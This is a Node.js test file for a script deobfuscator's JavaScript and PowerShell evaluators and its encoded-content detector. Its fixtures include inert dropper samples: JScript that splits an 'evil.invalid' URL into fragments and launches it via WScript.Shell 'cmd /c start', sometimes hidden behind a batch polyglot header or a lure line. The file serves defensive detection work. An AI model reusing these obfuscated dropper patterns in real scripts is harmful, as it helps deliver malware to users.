'use strict';
// script-eval-sound.test.js — a value the JavaScript and PowerShell
// evaluators show as resolved is the value the real engine gives (Node
// 22, PowerShell 7; each expected value below was read from them), or
// it is left unresolved: loops cut short, a `throw` or a label out of
// them, arms that change objects, `switch`, regular expression state, the
// rewrite of what is not known, and which text is read as JavaScript at
// all. The cases are inert: they print or name `.invalid` hosts.

const test = require('node:test');
const assert = require('node:assert/strict');

const D = require('../../scripts/misc/deobf_depth.js');
const { fuzz } = require('../../scripts/misc/js_eval_fuzz.js');

const L = D.loadLoupe({});
const SE = L.ScriptEval;

// The last line of a run's rewrite, on a budget small enough that a
// loop of a million passes is cut short.
function lastLine(E, src, maxSteps) {
  const b = SE.makeBudget({ maxSteps: maxSteps || 300000, ms: 20000 });
  const r = E.run([src], b)[0];
  return { line: r.text.trim().split('\n').pop(), r };
}
// The single literal a statement `f(<literal>)` was rewritten to, or null.
const JS_LIT = /^[\w.]+\((?:'((?:[^'\\]|\\.)*)'|"((?:[^"\\]|\\.)*)")\);?$/;
const PS_LIT = /^Write-Output\s+(?:'([^']*)'|([^\s'"()+]+))$/;
function literal(re, line) {
  const m = re.exec(line.trim());
  return m ? (m[1] !== undefined ? m[1] : m[2]).replace(/\\(.)/g, '$1') : null;
}
function js(src, steps) { const x = lastLine(L.JsEval, src, steps); return Object.assign(x, { value: literal(JS_LIT, x.line) }); }
function ps(src, steps) { const x = lastLine(L.PsEval, src, steps); return Object.assign(x, { value: literal(PS_LIT, x.line) }); }

// Resolved to `want`, or (want null) not resolved at all.
function jsIs(src, want, steps) {
  const { value, line } = js(src, steps);
  assert.equal(value, want, 'rewritten: ' + line);
}
function psIs(src, want, steps) {
  const { value, line } = ps(src, steps);
  assert.equal(value, want, 'rewritten: ' + line);
}

async function scan(text, formatTag, fileType) {
  const d = new L.EncodedContentDetector();
  return d.scan(text, new TextEncoder().encode(text), { fileType: fileType || '', formatTag });
}
const jsFindings = (list) => (list || []).filter(f => f && f.encoding === 'JScript deobfuscation');
const notes = (list) => (list || []).filter(f => f && f._incomplete);
const iocsOf = (list) => { const out = []; const walk = (l) => { for (const f of l || []) { for (const i of f.iocs || []) out.push(String(i.url)); walk(f.innerFindings); } }; walk(list); return out; };

const BIG = 3000000;

// ── JavaScript: loops cut short ───────────────────────────────────────────

test('JS cut: a throw out of a cut loop runs the catch around it (node: after)', () => {
  jsIs("var x = 'http://before.invalid/';\ntry { for (var i = 0; ; i++) { if (i > " + BIG + ") throw 'done'; } } catch (e) { x = 'http://after.invalid/'; }\nWScript.Echo('http://' + x + '!');", null);
});

test('JS cut: the URL a catch sets after a cut loop is not replaced by the decoy before it', async () => {
  const src = "var x = 'ht' + 'tp://decoy' + '.invalid/';\ntry { for (var i = 0; ; i++) { if (i > " + BIG + ") throw 'go'; } } catch (e) { x = 'ht' + 'tp://real' + '.invalid/'; }\nnew ActiveXObject('WScript.Shell').Run('cmd /c start ' + x);";
  const { line } = js(src);
  assert.doesNotMatch(line, /'cmd \/c start http:\/\/decoy/, line);
});

test('JS cut: break to a label out of a cut inner loop (node: before)', () => {
  jsIs("var x = 'http://before.invalid/';\nouter: for (var j = 0; j < 2; j++) { for (var i = 0; ; i++) { if (i > " + BIG + ") break outer; } x = 'http://inner-done.invalid/'; }\nWScript.Echo('http://' + x + '!');", null);
});

test('JS cut: a write only the last passes make is not taken as never made (node: after)', () => {
  jsIs("var x = 'before';\nvar i = 0; while (true) { i++; if (i > " + BIG + ") { x = 'after'; break; } }\nWScript.Echo('http://' + x + '.invalid/');", null);
});

test('JS cut: a return from a cut loop leaves what follows it in the function unknown', () => {
  jsIs("var g = 'early';\nfunction f() { for (var i = 0; ; i++) { if (i > " + BIG + ") return; } g = 'late'; }\nf();\nWScript.Echo('http://' + g + '.invalid/');", null);
});

test('JS cut: what a cut loop writes through a function, an alias, a closure is unknown (node: 3000000)', () => {
  jsIs("var o = { u: '' };\nvar p = o;\nfunction add(c) { o.u += c; }\nfor (var i = 0; i < " + BIG + "; i++) add(i % 2 ? 'a' : 'b');\nWScript.Echo('http://' + p.u.length + '.invalid/');", null);
});

test('JS cut: a regular expression\'s lastIndex moved by a cut loop is unknown (node: c)', () => {
  jsIs("var re = /\\w/g;\nvar s = 'abcdefghij';\nfor (var i = 0; i < 2000000; i++) { re.exec(s); }\nvar m = re.exec(s);\nWScript.Echo('http://' + (m ? m[0] : 'none') + '.invalid/');", null);
});

test('JS: a global regular expression keeps lastIndex; exec gives index (node: h3)', () => {
  jsIs("var re = /b/g;\nvar s = 'abbbb';\nfor (var i = 0; i < 2; i++) { re.exec(s); }\nvar m = re.exec(s);\nWScript.Echo('http://h' + (m ? m.index : 'none') + '.invalid/');", 'http://h3.invalid/');
  jsIs("var re = /b/g; re.test('abb'); re.test('abb');\nWScript.Echo('i' + re.lastIndex + re.test('abb') + re.lastIndex);", 'i3false0');
});

test('JS cut: the rewrite keeps the name of a value a cut loop made unknown', () => {
  const { r } = js("var s = 'x';\nwhile (true) { s += 'A'; }\nvar u = 'ht' + 'tp://evil.invalid/?q=' + s + '&z=1';\nnew ActiveXObject('WScript.Shell').Run(u);");
  assert.match(r.text, /var u = \('http:\/\/evil\.invalid\/\?q=' \+ s \+ '&z=1'\);/, r.text);
  assert.doesNotMatch(r.text, /\+\s*\+/);
});

test('JS: an operand that is not a name is bracketed in the rewrite', () => {
  const { r } = js("var re = /\\w/g;\nfor (var i = 0; i < 2000000; i++) { re.exec('abc'); }\nvar m = re.exec('abc');\nWScript.Echo('http://' + (m ? m[0] : 'none') + '.invalid/');");
  assert.doesNotMatch(r.text, /'http:\/\/' \+ m \?/, r.text);
});

// ── JavaScript: arms ──────────────────────────────────────────────────────

test('JS arms: a continue taken on an unknown value does not push for every pass (node: z)', () => {
  jsIs("var a = [];\nfor (var i = 0; i < 3; i++) {\n  if (WScript.Arguments.length == 0) continue;\n  a.push('x' + i);\n}\nWScript.Echo('http://' + a.join('-') + 'z.invalid/');", null);
});

test('JS arms: an object an arm changes is not changed for good (node: h, safe)', () => {
  jsIs("var a = ['h'];\nif (WScript.Arguments.length > 0) a.push('evil');\nWScript.Echo('http://' + a.join('') + '.invalid/');", null);
  jsIs("var o = { u: 'safe' };\nwhile (true) {\n  if (WScript.Arguments.length == 0) break;\n  o.u = 'evil';\n  break;\n}\nWScript.Echo('http://' + o.u + '.invalid/');", null);
  // Both arms leave it the same: still known.
  jsIs("var a = ['h'];\nif (WScript.Arguments.length > 0) { a.push('x'); a.pop(); } else { a.reverse(); }\nWScript.Echo('http://' + a.join('') + '.invalid/');", 'http://h.invalid/');
  // A property only one arm sets: unknown; the others stay.
  jsIs("var o = { k: 'v', j: 'w' };\nif (WScript.Arguments.length > 0) o.k = 'n';\nWScript.Echo(o.j + (o.k ? '' : ''));", null);
  jsIs("var o = { k: 'v', j: 'w' };\nif (WScript.Arguments.length > 0) o.k = 'n';\nWScript.Echo('j=' + o.j);", 'j=w');
});

test('JS arms: a throw inside an arm reaches the catch around it (node: R:sc)', () => {
  jsIs("var a = 's';\ntry { if (WScript.Arguments.length == 0) throw 'e'; } catch (e) { a += 'c'; }\nWScript.Echo('R:' + a);", null);
});

test('JS: a call not followed may throw: what the try block wrote after it is not taken as done', () => {
  jsIs("var g = 'a';\ntry { WScript.Probe(); g = 'b'; } catch (e) { }\nWScript.Echo('R:' + g);", null);
  // Nothing in the block may throw: the catch is not run.
  jsIs("var g = 'a';\ntry { g = 'b'; } catch (e) { g = 'c'; }\nWScript.Echo('R:' + g);", 'R:b');
});

test('JS: a return taken in an arm leaves the rest of the function unknown', () => {
  jsIs("var g = 'early';\nfunction f() { if (WScript.Arguments.length == 0) return; g = 'late'; }\nf();\nWScript.Echo('R:' + g);", null);
});

test('JS: a loop on an unknown value runs its passes until they settle (node: evil)', () => {
  jsIs("var x = 0, y = 'safe';\nwhile (WScript.Arguments.length == 0 && x < 5) { if (x == 1) y = 'evil'; x = 1; }\nWScript.Echo('R:' + y);", null);
  jsIs("for (var i = 0; i < WScript.Arguments.length; i++) {}\nWScript.Echo('R:' + i);", null);
});

test('JS: labels: break and continue to a label, a labelled block', () => {
  jsIs("var s = '';\nouter: for (var i = 0; i < 3; i++) { for (var j = 0; j < 3; j++) { if (j == 1) continue outer; if (i == 2) break outer; s += i + '' + j; } }\nWScript.Echo('R:' + s);", 'R:0010');
  jsIs("var s = 'a';\nb: { s += 'b'; break b; s += 'c'; }\nWScript.Echo('R:' + s);", 'R:ab');
});

// ── JavaScript: switch ────────────────────────────────────────────────────

test('JS switch: on an unknown value a case falls through to its break (node: ab; acd and ad otherwise)', () => {
  const { line } = js("var s = 'a';\nswitch (WScript.Arguments.length) {\n  case 0: s += 'b'; break;\n  case 1: s += 'c';\n  default: s += 'd';\n}\nWScript.Echo('http://' + s + '.invalid/');");
  assert.equal(literal(JS_LIT, line), null, line);
  assert.match(line, /'http:\/\/' \+ s \+ '\.invalid\/'/, 'no empty operand: ' + line);
  jsIs("var s = 'a';\nswitch (WScript.Arguments.length) { case 0: s = 'x'; case 1: s = 'y'; break; default: s = 'y'; }\nWScript.Echo('R:' + s);", 'R:y');
});

test('JS switch: five switches on an unknown value do not end the evaluation', () => {
  const src = "var n = WScript.Arguments.length, m = 0;\n" + 'switch (n) { case 0: m = 1; break; default: m = 2; }\n'.repeat(5)
    + "var a = ['ht', 'tp', '://', 'ev', 'il', '.inv', 'alid', '/x'];\nvar p = a.join('');\neval('WScript.Echo(\"' + p + '\")');";
  const b = SE.makeBudget({});
  const r = L.JsEval.run([src], b)[0];
  assert.match(r.layers.map(l => l.code).join('\n'), /http:\/\/evil\.invalid\/x/);
});

// ── JavaScript: differential fuzzing against Node ─────────────────────────

test('JS: random programs over unknown values give no wrong value (js_eval_fuzz)', () => {
  for (const o of [{ seeds: 60, start: 1 }, { seeds: 60, start: 501, labels: true }]) {
    const lines = [];
    const res = fuzz(L, Object.assign({ log: (l) => lines.push(l) }, o));
    assert.equal(res.summary.wrong + res.summary.unsound, 0, lines.join('\n'));
    assert.ok(res.summary.resolved > 5, 'some resolve: ' + JSON.stringify(res.summary));
  }
});

// ── PowerShell: loops cut short ───────────────────────────────────────────

const PS_CUT = [
  ['a function writing $script:s', "$s = 'a'\nfunction add { $script:s += 'b' }\nfor ($i = 0; $i -lt 3000000; $i++) { add }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['a dot-sourced block', "$s = 'a'\nfor ($i = 0; $i -lt 3000000; $i++) { . { $s += 'b' } }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['& $sb', "$s = 'a'\n$add = { $script:s += 'b' }\nfor ($i = 0; $i -lt 3000000; $i++) { & $add }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['iex', "$s = 'a'\nfor ($i = 0; $i -lt 3000000; $i++) { iex '$s += ''b''' }\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
  ['a second name for a hashtable', "$h = @{ n = 0 }\n$g = $h\nfor ($i = 0; $i -lt 3000000; $i++) { $h.n++ }\nWrite-Output ('http://' + $g.n + '.invalid/')"],
  ['a second name for a list', "$list = [System.Collections.Generic.List[string]]::new()\n$alias = $list\nfor ($i = 0; $i -lt 3000000; $i++) { $list.Add('x') }\nWrite-Output ('http://' + $alias.Count + '.invalid/')"],
  ['a second name for an ArrayList', "$list = New-Object System.Collections.ArrayList\n$alias = $list\nfor ($i = 0; $i -lt 3000000; $i++) { [void]$list.Add('x') }\nWrite-Output ('http://' + $alias.Count + '.invalid/')"],
  ['a second name for an array', "$a = @(0)\n$b = $a\nfor ($i = 0; $i -lt 3000000; $i++) { $a[0]++ }\nWrite-Output ('http://' + $b[0] + '.invalid/')"],
  ['a throw to the catch around it', "$x = 'before'\ntry { for ($i = 0; ; $i++) { if ($i -gt 3000000) { throw 'done' } } } catch { $x = 'after' }\nWrite-Output ('http://' + $x + '.invalid/')"],
  ['break to a label', "$x = 'before'\n:outer for ($j = 0; $j -lt 2; $j++) { for ($i = 0; ; $i++) { if ($i -gt 3000000) { break outer } }; $x = 'innerdone' }\nWrite-Output ('http://' + $x + '.invalid/')"],
  ['a write its last pass makes', "$x = 'before'\nwhile ($true) { $i++; if ($i -gt 3000000) { $x = 'after'; break } }\nWrite-Output ('http://' + $x + '.invalid/')"],
  ['a body past 20 000 nodes', "$s = 'a'\nfor ($i = 0; $i -lt 1000; $i++) {\n" + '$j=1;'.repeat(6000) + "\n$s += 'b'\n}\nWrite-Output ('http://' + $s.Length + '.invalid/')"],
];
for (const [name, src] of PS_CUT) {
  test('PS cut: ' + name + ': not resolved to a half-built value', () => {
    const { value, line, r } = ps(src);
    assert.ok(r.counts.loopsCut >= 1 || r.stopped, 'cut or stopped: ' + line);
    assert.equal(value, null, 'rewritten: ' + line);
  });
}

// The same loops, short: resolved, to what PowerShell 7 prints.
const PS_SHORT = [
  ["$s = 'a'\nfunction add { $script:s += 'b' }\nfor ($i = 0; $i -lt 3; $i++) { add }\nWrite-Output ('http://' + $s.Length + '.invalid/')", 'http://4.invalid/'],
  ["$s = 'a'\nfor ($i = 0; $i -lt 3; $i++) { iex '$s += ''b''' }\nWrite-Output ('http://' + $s.Length + '.invalid/')", 'http://4.invalid/'],
  ["$h = @{ n = 0 }\n$g = $h\nfor ($i = 0; $i -lt 3; $i++) { $h.n++ }\nWrite-Output ('http://' + $g.n + '.invalid/')", 'http://3.invalid/'],
  ["$list = New-Object System.Collections.ArrayList\n$alias = $list\nfor ($i = 0; $i -lt 3; $i++) { [void]$list.Add('x') }\nWrite-Output ('http://' + $alias.Count + '.invalid/')", 'http://3.invalid/'],
  ["$x = 'before'\ntry { for ($i = 0; ; $i++) { if ($i -gt 3) { throw 'done' } } } catch { $x = 'after' }\nWrite-Output ('http://' + $x + '.invalid/')", 'http://after.invalid/'],
  ["$x = 'before'\n:outer for ($j = 0; $j -lt 2; $j++) { for ($i = 0; ; $i++) { if ($i -gt 3) { break outer } }; $x = 'innerdone' }\nWrite-Output ('http://' + $x + '.invalid/')", 'http://before.invalid/'],
  ["$x = 'before'\nwhile ($true) { $i++; if ($i -gt 3) { $x = 'after'; break } }\nWrite-Output ('http://' + $x + '.invalid/')", 'http://after.invalid/'],
];
test('PS: the same loops, short, resolve to what PowerShell prints', () => {
  for (const [src, want] of PS_SHORT) psIs(src, want);
});

test('PS: a throw out of a function reaches the try around the call', () => {
  psIs("$x = 'a'\nfunction f { throw 'e' }\ntry { f; $x = 'b' } catch { }\nWrite-Output ('R' + $x)", null);
});

test('PS: a loop on an unknown value runs its passes until they settle', () => {
  psIs("$y = 'safe'; $x = 0\nwhile ($env:NOPE_UNKNOWN_X -and $x -lt 5) { if ($x -eq 1) { $y = 'evil' }; $x = 1 }\nWrite-Output ('R' + $y)", null);
});

// ── Which text runs as JavaScript ─────────────────────────────────────────

const DROPPER = "var p = ['ht', 'tp', '://', 'ev', 'il', '.inv', 'alid', '/x'].join('');\nvar sh = new ActiveXObject('WScript.Shell');\nsh.Run('cmd /c start ' + p);\n";
const GATE_IN = [
  ['a batch / JScript polyglot header', '@if (@CodeSection == @Batch) @then\n@echo off\ncscript //nologo //e:jscript "%~f0" %*\ngoto :eof\n@end\n' + DROPPER, 'bat', 'bat'],
  ['a line of prose before it', 'Hello, please find the updated invoice script below. Save it as a file and run it to see the totals for this quarter.\n\n' + DROPPER, 'plaintext', 'txt'],
  ['JScript conditional compilation', '/*@cc_on\n@if (@_jscript_version >= 5)\n@end @*/\n@set @x = 1\n' + DROPPER, 'js', 'js'],
  ['"Run me." on one line', 'Run me.\nvar p = ["ht", "tp", "://", "ev", "il", ".inv", "alid", "/x"].join("");\nnew ActiveXObject("WScript.Shell").Run("cmd /c start " + p);\n', 'vbs', 'txt'],
];
for (const [name, text, tag, ext] of GATE_IN) {
  test('gate: a short dropper under ' + name + ' runs', async () => {
    const fl = await scan(text, tag, ext);
    assert.ok(jsFindings(fl).length, 'a JScript finding');
    assert.ok(iocsOf(fl).some(u => /evil\.invalid\/x/.test(u)), JSON.stringify(iocsOf(fl)));
  });
}

const GATE_OUT = [
  ['PowerShell', "$p = 'ht' + 'tp://'\n$d = 'ev' * 2\n$u = $p + $d + '.invalid/x'\n"],
  ['Python', "x = 'ht' + 'tp://'\nd = 'ev' * 2\nu = x + d + '.invalid/x'\nprint(u)\n"],
  ['Ruby', "x = 'ht' + 'tp://'\nd = 'ev' * 2\nu = x + d + '.invalid/x'\nputs u\n"],
];
for (const [name, text] of GATE_OUT) {
  for (const tag of ['plaintext', 'ps1', 'py', '']) {
    test('gate: ' + name + ' tagged ' + (tag || 'nothing') + ' is not evaluated as JavaScript', async () => {
      const fl = await scan(text, tag);
      assert.equal(jsFindings(fl).length, 0, JSON.stringify(jsFindings(fl).map(f => f.iocs)));
      assert.ok(!iocsOf(fl).some(u => /NaN/.test(u)), JSON.stringify(iocsOf(fl)));
    });
  }
}

test('gate: a quoted table is data, not a program', () => {
  const text = '"a","b","c"\n"1","2","3"\n'.repeat(50);
  const b = SE.makeBudget({});
  const p = L.JsEval.parseProgram(text, b);
  assert.equal(L.JsEval.readsAsJs(p, ''), false);
});

// ── Notes ─────────────────────────────────────────────────────────────────

test('notes: a browser dropper whose run stops says so', async () => {
  const fl = await scan("var k = 0;\n'x'.repeat(1000000).split('').forEach(function (c) { k = k ^ c.charCodeAt(0); });\nvar p = ['ht', 'tp', '://', 'ev', 'il', '.inv', 'alid', '/x'].join('');\neval('window.location = \"' + p + '\"');\n", 'js', 'js');
  assert.equal(notes(fl).length, 1, JSON.stringify(fl.map(f => f.hint)));
});

test('notes: a WSH script that counts and prints is quiet when its loop is cut short', async () => {
  const fl = await scan('// Sum the numbers below a limit.\nvar n = 0;\nfor (var i = 0; i < 3000000; i++) { n += i % 7; }\nWScript.Echo("total: " + n);\n', 'js', 'js');
  assert.equal(notes(fl).length, 0, JSON.stringify(fl.map(f => f.hint)));
});

test('memory: a template literal is counted at about what it holds', () => {
  const src = '`${a}`;'.repeat(20000);
  const b = SE.makeBudget({ maxMem: 1e10, maxSteps: 1e9, ms: 60000 });
  L.JsEval.parseProgram(src, b);
  assert.ok(b.mem / 20000 > 400, 'bytes a template: ' + Math.round(b.mem / 20000));
});

